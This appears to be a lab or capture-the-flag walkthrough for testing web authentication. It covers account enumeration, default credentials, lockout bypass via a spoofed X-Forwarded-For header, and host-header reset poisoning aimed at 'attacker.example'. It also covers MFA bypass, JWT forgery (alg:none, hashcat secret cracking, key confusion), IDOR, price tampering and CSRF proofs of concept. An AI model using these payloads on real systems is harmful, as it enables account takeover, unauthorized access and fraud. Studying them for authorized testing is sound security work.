# 🪶 Common Attacks — Live Walkthrough

Use only against authorized targets. Prioritize the scenario's surface and stop once you have its answer. This phase proves logic flaws by comparing two states — two accounts, before/after a step, with/without a token — never by a single payload alone.

## Summary

1. **Prepare:** inventory login/registration/reset/MFA/session surfaces from Phase 1; register a second account (`<USER_B>`) now.
2. **Detect:** probe one surface at a time — enumeration, lockout, auth-flag tamper, cookie attributes, an ID swap — and read the diff against a clean baseline.
3. **Route:** use the response table below to choose a channel.
4. **Confirm:** reproduce the flaw with a clean comparison (two accounts, two requests) — a changed response alone is not proof.
5. **Escalate:** turn a confirmed IDOR into privilege escalation, a confirmed CSRF into a PoC, a confirmed JWT weakness into a forged token — only as far as the question needs.
6. **Close:** record the surface, tampered value, comparison, WSTG ID and exact answer; preserve files outside Kali before a reset.

### What the response did, and what it means

| Response | Meaning | Next |
|---|---|---|
| Login/register/reset error text differs for valid vs. invalid username | Account enumeration | Block B |
| Account locks after N attempts, or never locks | Lockout present/absent | Block C |
| Flipping a flag/cookie/role grants access without a real credential | Client-trust auth bypass | Block D |
| Reset link uses attacker-controlled `Host`, or token repeats/predictable | Reset takeover candidate | Block E |
| Post-MFA page loads, or a flag bypasses the second factor | MFA bypass | Block F |
| Cookie missing `Secure`/`HttpOnly`/`SameSite`, or no HSTS header | Session/transport weakness | Block G |
| Same session ID survives login, or works after logout/timeout | Fixation / improper invalidation | Block H |
| Session ID or data leaks in URL/Referer, or a stale attribute crosses workflows | Exposure / puzzling | Block I |
| JWT accepts `alg:none`, a weak secret, or an expired token | JWT forgery | Block J |
| Swapping an ID in an authenticated request returns another user's/role's data | IDOR / privilege escalation | Block K |
| A client-supplied price/quantity/step order is trusted without server recheck | Business logic flaw | Block L |
| `403`, identical response, consistent behaviour | Control working here | Troubleshooting, then the next surface |

**Payload convention:** `<USER_A>`/`<USER_B>` are two distinct accounts; `<ADMIN>` is a higher-privilege account when one exists; `<ID>`/`<OBJID>` is a swappable object reference; `<TOKEN>` is a CSRF/reset/MFA value; `<JWT>` is a captured token. Keep two Repeater tabs or two browser profiles open — most tests are "take A's request, change one value, send as/against B".

## A. Prepare

```bash
mkdir -p recon
grep -rohE 'name="[^"]*(user|pass|token|csrf|role|id)[^"]*"' recon/ 2>/dev/null | sort -u
```

Pull login, registration, password-reset, MFA, logout and account pages from Phase 1. Register `<USER_B>` if self-registration is open. Save a clean authenticated request per account to `recon/req-a.txt` / `recon/req-b.txt`.

## B. Accounts and enumeration

```text
POST /login   user=<KNOWN_VALID>&pass=wrongpass123
POST /login   user=definitely-not-a-user&pass=wrongpass123
```

Different error text, status or timing between the two confirms enumeration. Repeat on register/forgot-password forms — each is a separate oracle. On registration, try tampering a hidden `role=` field; on provisioning, check whether temporary passwords are predictable.

## C. Credentials and lockout

```text
admin:admin   admin:password   root:root   administrator:admin
```

Confirm login posts over HTTPS only (`curl -I` on the HTTP URL — expect a redirect, not a `200` form). Send 5–10 wrong attempts to test lockout; retry with `X-Forwarded-For` incremented each time to see if lockout resets on a spoofable header. Try a weak password (`123456`, the username itself) on registration/change — accepted with no complexity check is the finding.

## D. Authentication bypass logic

```text
GET /dashboard                         (forced browsing, no login at all)
Cookie: authenticated=false → true     (cookie/flag tamper)
{"success":false} → {"success":true}   (response tamper)
X-HTTP-Method-Override: GET            (verb tampering)
```

Request a protected page directly; flip a client-trusted boolean/role in a cookie or intercepted response; in a multi-step login, request step 2 directly without completing step 1. Access granted on any of these without a real credential confirms the bypass.

## E. Reset, remember-me, alt channels

```text
POST /forgot-password HTTP/1.1
Host: attacker.example

email=<USER_A_EMAIL>
```

Check the emailed reset link's domain — if built from the `Host` header, a poisoned host leaks the token. Request two resets in a row and diff the tokens for a pattern; confirm a used/old token is actually invalidated. Decode a remember-me cookie (`base64 -d`) for a forgeable pattern. After logout, check cached pages still render (`Cache-Control`/`Pragma` headers).

## F. MFA

```text
1. Request the post-MFA page directly after only completing step 1.
2. Flip "mfa_required":true → false in an intercepted response.
3. Submit any code and see if it is actually validated.
4. Reuse a "trust this device" cookie on a different session.
```

Any of these succeeding without a real second factor confirms the bypass.

## G. Session cookies and HSTS

```bash
curl -sk -I "<SCHEME>://<VHOST>/login" -c - | grep -i "set-cookie\|strict-transport"
```

Missing `Secure` → interceptable over HTTP. Missing `HttpOnly` → JS-readable (pairs with a found XSS). Missing `SameSite` → feeds CSRF (block below). Missing `Strict-Transport-Security` → no forced HTTPS upgrade.

## H. Fixation, timeout, logout

```text
GET /login;jsessionid=<ATTACKER_CHOSEN_ID>     then log in — same ID after? Fixation confirmed.
```

Replay a session cookie after logout, and after an idle period past any stated timeout — still accepted on either means the server never invalidated it.

## I. Exposure, puzzling, hijacking

Check the session ID or sensitive data never appears in a URL or `Referer`. Start one workflow (e.g., password reset) partway, then jump to a second unrelated one and see if the first's session attribute is trusted there (puzzling). Capture several session IDs and compare entropy; test whether two concurrent sessions from different IPs are both accepted with no challenge.

## J. JWT

```bash
echo "<JWT_HEADER>" | base64 -d; echo "<JWT_PAYLOAD>" | base64 -d
```

```text
alg:none accepted?            → strip signature, set alg to none, resend
Weak HS256 secret?            → hashcat -a 0 -m 16500 <JWT_FILE> <WORDLIST>
RS256→HS256 confusion?        → re-sign with the server's public key as HMAC secret
kid path traversal?           → point kid at a predictable local file
Expired token still accepted? → replay after exp
```

Confirm by sending the forged token to a protected endpoint — a response, not just a decode, is the finding.

## K. IDOR and privilege escalation

```text
GET /api/orders/1042     (USER_A's own object)
GET /api/orders/1043     (USER_B's ID, sent as USER_A)
```

`<USER_B>`'s data rendering confirms horizontal IDOR. For vertical escalation, request an admin-only endpoint directly as a low-privilege user, or replay a role-change request against your own account. Also test older API versions/different HTTP methods for the same endpoint — access control sometimes diverges between them.

## L. Business logic

```json
{"item":"sku123","quantity":1,"price":99.99} → {"item":"sku123","quantity":1,"price":0.01}
```

Let the scenario pick the flow. Tamper a price/quantity/discount field the server should recompute; try skipping a workflow step by requesting a later step's endpoint directly; resubmit a one-time action (coupon, vote) to test reuse; fire a sensitive action twice in parallel (Burp's "Send group in parallel") to test for a race condition. A tampered value only counts if the *response total* actually reflects it.

## M. Close

Build a CSRF PoC (auto-submitting HTML form) for any state-changing request missing a validated per-session token; confirm it fires while the victim's cookie is attached. Record surface, tampered value, comparison, WSTG ID and exact answer. Copy everything to host storage before a reset.

## Troubleshooting

| What happens | What to do |
|---|---|
| No enumeration signal | Try register/forgot-password too; compare timing, not just text |
| Lockout/MFA test is silent | A few more bounded attempts; check for a spoofable reset header |
| Tamper changes nothing | Confirm you edited the value the server actually reads; try cookie *and* body variants |
| IDOR swap blocked | Try a different ID format, HTTP method, or API version |
| JWT forgery rejected | Re-check header/payload structure matches exactly; confirm the algorithm the server accepts |
| Business logic tamper accepted but total unchanged | Server recomputed server-side — not a finding |
| `403`/identical everywhere | Control is working; move to the next surface |
| Kali resets | Restore saved requests/tokens/PoCs from host storage; re-register test accounts |

For extended variants, flag references and worked examples, see the [cheatsheet](<./📜 cheatsheet.md>).
